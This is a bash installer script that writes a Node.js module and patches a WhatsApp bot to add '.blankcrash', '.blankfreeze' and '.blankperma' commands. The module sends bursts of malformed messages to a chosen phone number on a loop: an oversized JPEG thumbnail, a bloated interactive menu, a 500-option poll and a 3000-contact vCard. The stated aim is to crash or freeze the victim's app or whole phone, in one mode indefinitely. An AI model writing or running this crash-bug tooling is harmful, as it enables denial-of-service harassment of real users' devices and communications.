#!/data/data/com.termux/files/usr/bin/bash
set -e
cd "$(dirname "$0")"

echo "[1/4] writing bughard-blank.js"
cat > bughard-blank.js << 'BH_EOF'
'use strict';
// bughard-blank.js — blankcrash / blankfreeze / blankperma payload runners
const chalk = require('chalk');
const fs = require('fs-extra');
const path = require('path');

const STATE_PATH = path.join(process.cwd(), 'blank-jobs.json');
const _jobs = new Map();   // jobId -> { type, target, startedAt, stopAt, count, interval }
let _seq = 0;

function _load() {
  try { const d = fs.readJsonSync(STATE_PATH); if (d && d.jobs) return d.jobs; } catch {}
  return [];
}
function _save() {
  const arr = [..._jobs.values()].map(j => ({
    id: j.id, type: j.type, target: j.target,
    startedAt: j.startedAt, stopAt: j.stopAt, count: j.count
  }));
  try { fs.writeJsonSync(STATE_PATH, { jobs: arr }, { spaces: 2 }); } catch {}
}

const _sleep = ms => new Promise(r => setTimeout(r, ms));
const _rand = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;
const _hex = n => Array.from({ length: n }, () => Math.floor(Math.random() * 16).toString(16)).join('');

// ---- payload templates ----

// 1. oversize jpeg thumb block (forces client decode stall)
function _oversizeJpeg(sock, target) {
  const thumb = Buffer.alloc(65536, 0xff);
  return sock.relayMessage(target, {
    imageMessage: {
      url: 'https://mmg.whatsapp.net/d/' + _hex(20),
      mimetype: 'image/jpeg',
      fileSha256: Buffer.alloc(32),
      fileLength: 0,
      height: 4096,
      width: 4096,
      mediaKey: Buffer.alloc(32),
      fileEncSha256: Buffer.alloc(32),
      directPath: '/v/t62.7118-24/',
      mediaKeyTimestamp: Math.floor(Date.now() / 1000),
      jpegThumbnail: thumb,
      caption: '\u200B'.repeat(2048)
    }
  }, { messageId: 'BLK_IMG_' + Date.now() + '_' + _seq });
}

// 2. fat interactive message (many rows, forces nativeFlow parser grind)
function _fatInteractive(sock, target) {
  const rows = Array.from({ length: 100 }, (_, i) => ({
    header: 'h' + i, title: 't' + i, description: 'd'.repeat(200), id: 'x' + i
  }));
  const btn = {
    name: 'quick_reply',
    buttonParamsJson: JSON.stringify({ title: 'n', sections: [{ title: 's', rows }] })
  };
  return sock.relayMessage(target, {
    interactiveMessage: {
      body: { text: 'f'.repeat(4096) },
      nativeFlowMessage: {
        messageParamsJson: JSON.stringify({
          name: 'main_menu',
          paramsJson: { screen: 'main_menu', buttons: [btn, btn, btn, btn] }
        })
      }
    }
  }, { messageId: 'BLK_INT_' + Date.now() + '_' + _seq });
}

// 3. malformed poll (Apple + Android both grind parse)
function _poisonPoll(sock, target) {
  return sock.sendMessage(target, {
    poll: {
      name: 'p'.repeat(2000),
      values: Array.from({ length: 500 }, (_, i) => 'opt_' + i + '_' + 'x'.repeat(50)),
      selectableCount: 500
    }
  });
}

// 4. mega vcard (contacts parser OOM path)
function _megaVcard(sock, target) {
  const contacts = Array.from({ length: 3000 }, (_, i) => ({
    name: 'c' + i, phoneNumber: '+1' + String(1000000000 + i)
  }));
  return sock.sendMessage(target, { contacts: { displayName: 'x', contacts } });
}

// 5. mixed burst — fires one of each in quick succession
async function _mixedBurst(sock, target) {
  await _oversizeJpeg(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await _fatInteractive(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await _poisonPoll(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await _megaVcard(sock, target).catch(() => {});
}

// ---- job runners ----

async function _runJob(sock, job) {
  const isPerma = job.type === 'blankperma';
  const interval = isPerma ? 30000 : _rand(800, 1800);
  while (_jobs.has(job.id)) {
    if (!isPerma && Date.now() >= job.stopAt) {
      console.log(chalk.yellow('[BLANK] job ' + job.id + ' duration complete'));
      _jobs.delete(job.id);
      _save();
      break;
    }
    try {
      await _mixedBurst(sock, job.target);
      job.count = (job.count || 0) + 1;
    } catch (e) {
      console.log(chalk.red('[BLANK] burst err:'), e.message);
    }
    await _sleep(interval);
  }
}

// ---- public API ----

function start(type, sock, target, count) {
  // duration mapping: 1000 count = 2h. count in 1..1000.
  count = Math.max(1, Math.min(1000, Number(count) || 100));
  const totalMs = (count / 1000) * 2 * 60 * 60 * 1000;   // 1000 -> 2h
  const id = type + '_' + (++_seq) + '_' + Date.now();
  const job = {
    id, type, target,
    startedAt: Date.now(),
    stopAt: type === 'blankperma' ? Infinity : Date.now() + totalMs,
    count: 0
  };
  _jobs.set(id, job);
  _save();
  console.log(chalk.cyan('[BLANK] started ' + type + ' -> ' + target + ' duration ' + Math.round(totalMs/60000) + 'min'));
  _runJob(sock, job).catch(e => console.log(chalk.red('[BLANK] job crash:'), e.message));
  return { id, durationMs: totalMs };
}

function stop(id) {
  if (!_jobs.has(id)) return false;
  _jobs.delete(id);
  _save();
  return true;
}
function stopAll(target) {
  let n = 0;
  for (const [id, j] of _jobs.entries()) {
    if (!target || j.target === target) { _jobs.delete(id); n++; }
  }
  if (n) _save();
  return n;
}
function list() { return [..._jobs.values()].map(j => ({ id: j.id, type: j.type, target: j.target, sent: j.count })); }

module.exports = { start, stop, stopAll, list };
BH_EOF
echo "  ✓ bughard-blank.js written"

echo "[2/4] patching daniel.js — require + new cases"
cat > patch-blank.js << 'PJS_EOF'
'use strict';
const fs = require('fs');
const { execSync } = require('child_process');
const TARGET = 'daniel.js';
const BACKUP = TARGET + '.bak-blank-' + Date.now();
let src = fs.readFileSync(TARGET, 'utf8');
fs.writeFileSync(BACKUP, src);
let changes = [];

// 1) require bughard-blank
if (!src.includes("require('./bughard-blank')")) {
  const anchor = "const bughard = require('./bughard')";
  if (src.includes(anchor)) {
    src = src.replace(anchor, anchor + "\nconst bugblank = require('./bughard-blank')");
    changes.push('require bughard-blank');
  } else {
    const eol = src.indexOf('\n');
    src = src.slice(0, eol + 1) + "const bugblank = require('./bughard-blank')\n" + src.slice(eol + 1);
    changes.push('require bughard-blank (fallback)');
  }
}

// 2) insert new cases right before the bug menu case
const insertBefore = '            case "bugs":\n            case "bugmenu": {';
const newCases = [
'            case "blankcrash": {',
'                const _bcT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\\D/g, "");',
'                if (!_bcT) return await daddyshy.sendMessage(from, { text: "❌ .blankcrash <number> [count 1-1000]" }, { quoted: msg });',
'                const _bcN = parseInt(args[1]) || 100;',
'                const _bcR = bugblank.start("blankcrash", daddyshy, _bcT + "@s.whatsapp.net", _bcN);',
'                return await daddyshy.sendMessage(from, { text: "⚡ BLANKCRASH -> " + _bcT + "\\nDuration: ~" + Math.round(_bcR.durationMs/60000) + "min\\nJob: " + _bcR.id }, { quoted: msg });',
'            }',
'            case "blankfreeze": {',
'                const _bfT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\\D/g, "");',
'                if (!_bfT) return await daddyshy.sendMessage(from, { text: "❌ .blankfreeze <number> [count 1-1000]" }, { quoted: msg });',
'                const _bfN = parseInt(args[1]) || 500;',
'                const _bfR = bugblank.start("blankfreeze", daddyshy, _bfT + "@s.whatsapp.net", _bfN);',
'                return await daddyshy.sendMessage(from, { text: "🧊 BLANKFREEZE -> " + _bfT + "\\nDuration: ~" + Math.round(_bfR.durationMs/60000) + "min\\nJob: " + _bfR.id }, { quoted: msg });',
'            }',
'            case "blankperma": {',
'                const _bpT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\\D/g, "");',
'                if (!_bpT) return await daddyshy.sendMessage(from, { text: "❌ .blankperma <number>" }, { quoted: msg });',
'                const _bpR = bugblank.start("blankperma", daddyshy, _bpT + "@s.whatsapp.net", 1000);',
'                return await daddyshy.sendMessage(from, { text: "💀 BLANKPERMA -> " + _bpT + "\\nRuns until reboot. Stop: .blankstop " + _bpR.id }, { quoted: msg });',
'            }',
'            case "blankstop": {',
'                const _bsId = args[0];',
'                const _bsN = _bsId ? (bugblank.stop(_bsId) ? 1 : 0) : bugblank.stopAll();',
'                return await daddyshy.sendMessage(from, { text: "🛑 Stopped " + _bsN + " job(s)." }, { quoted: msg });',
'            }',
'            case "blanklist": {',
'                const _bl = bugblank.list();',
'                const _blTxt = _bl.length',
'                    ? _bl.map(j => "• " + j.id + "\\n  " + j.type + " -> " + j.target.replace("@s.whatsapp.net","") + "\\n  sent: " + j.sent).join("\\n")',
'                    : "No active blank jobs.";',
'                return await daddyshy.sendMessage(from, { text: "```" + _blTxt + "```" }, { quoted: msg });',
'            }',
''].join('\n');

if (src.includes('case "blankcrash"')) {
  changes.push('cases already present, skipped');
} else if (src.includes(insertBefore)) {
  src = src.replace(insertBefore, newCases + insertBefore);
  changes.push('5 new cases inserted');
} else {
  console.error('ERR: bug menu case marker not found');
  process.exit(1);
}

fs.writeFileSync(TARGET, src);
try {
  execSync('node --check daniel.js', { cwd: __dirname, stdio: 'pipe' });
  console.log('  ✓ SYNTAX OK — ' + changes.join(', '));
  console.log('  ✓ backup: ' + require('path').basename(BACKUP));
} catch (e) {
  fs.copyFileSync(BACKUP, TARGET);
  console.error('  ✗ SYNTAX ERROR — rolled back');
  console.error(e.stderr ? e.stderr.toString() : e.message);
  process.exit(1);
}
PJS_EOF
node patch-blank.js

echo "[3/4] patching bughard-blank into bug menu nav"
cat > patch-nav.js << 'NAV_EOF'
'use strict';
const fs = require('fs');
const { execSync } = require('child_process');
const TARGET = 'bugmenu-scale.js';
const BACKUP = TARGET + '.bak-nav-' + Date.now();
let src = fs.readFileSync(TARGET, 'utf8');
fs.writeFileSync(BACKUP, src);

const oldRow = "        _makeRow('Extra','ᴇxᴛʀᴀ','Ban / kick / utilities','.bugmenu extra'),";
const newRow = oldRow + "\n        _makeRow('Blank','ʙʟᴀɴᴋ ʙᴜɢ','Crash / freeze / perma','.bugmenu blank'),";

if (src.includes("_makeRow('Blank'")) {
  console.log('  ℹ nav already patched');
} else if (src.includes(oldRow)) {
  src = src.replace(oldRow, newRow);
  fs.writeFileSync(TARGET, src);
  console.log('  ✓ nav row added');
} else {
  console.error('  ✗ nav marker not found');
  process.exit(1);
}

// add blank tab text
if (!src.includes("  blank: `")) {
  const lastTab = '  perma: `';
  const idx = src.indexOf(lastTab);
  if (idx !== -1) {
    const blankTab = [
      "  blank: `╭⎔ \\`ʙʟᴀɴᴋ ʙᴜɢ\\`",
      "友 ☇ .blankcrash <num> [count] — WhatsApp hook (swipe dead)",
      "友 ☇ .blankfreeze <num> [count] — Whole-phone freeze",
      "友 ☇ .blankperma <num> — Persist until victim reboots",
      "友 ☇ .blankstop <id|all> — Kill running job",
      "友 ☇ .blanklist — Active jobs",
      "╰━━━━━━━━━━━━━━⬣",
      "count 1-1000 · 1000 = 2h · perma = no cap",
      "ʙᴀᴄᴋ → .ʙᴜɢᴍᴇɴᴜ ʜᴏᴍᴇ`,",
      ""
    ].join('\n');
    src = src.slice(0, idx) + blankTab + src.slice(idx);
    fs.writeFileSync(TARGET, src);
    console.log('  ✓ blank tab text added');
  }
}

// update prebuild tab list
src = src.replace(
  /const tabs = \['home','android','ios','group','extra','perma'\]/,
  "const tabs = ['home','android','ios','group','extra','perma','blank']"
);

// update send() valid tab list
src = src.replace(
  /if \(!\['home','android','ios','group','extra','perma'\]\.includes\(tab\)\) tab = 'home'/,
  "if (!['home','android','ios','group','extra','perma','blank'].includes(tab)) tab = 'home'"
);

fs.writeFileSync(TARGET, src);
try {
  execSync('node --check ' + TARGET, { cwd: __dirname, stdio: 'pipe' });
  console.log('  ✓ SYNTAX OK');
} catch (e) {
  fs.copyFileSync(BACKUP, TARGET);
  console.error('  ✗ SYNTAX ERROR — rolled back');
  console.error(e.stderr ? e.stderr.toString() : e.message);
  process.exit(1);
}
NAV_EOF
node patch-nav.js

echo "[4/4] verifying"
node --check daniel.js && echo "  ✓ daniel.js valid"
node --check bughard-blank.js && echo "  ✓ bughard-blank.js valid"
node --check bugmenu-scale.js && echo "  ✓ bugmenu-scale.js valid"
echo ""
echo "DONE. New commands: .blankcrash .blankfreeze .blankperma .blankstop .blanklist"
echo "Restart: node index.js"
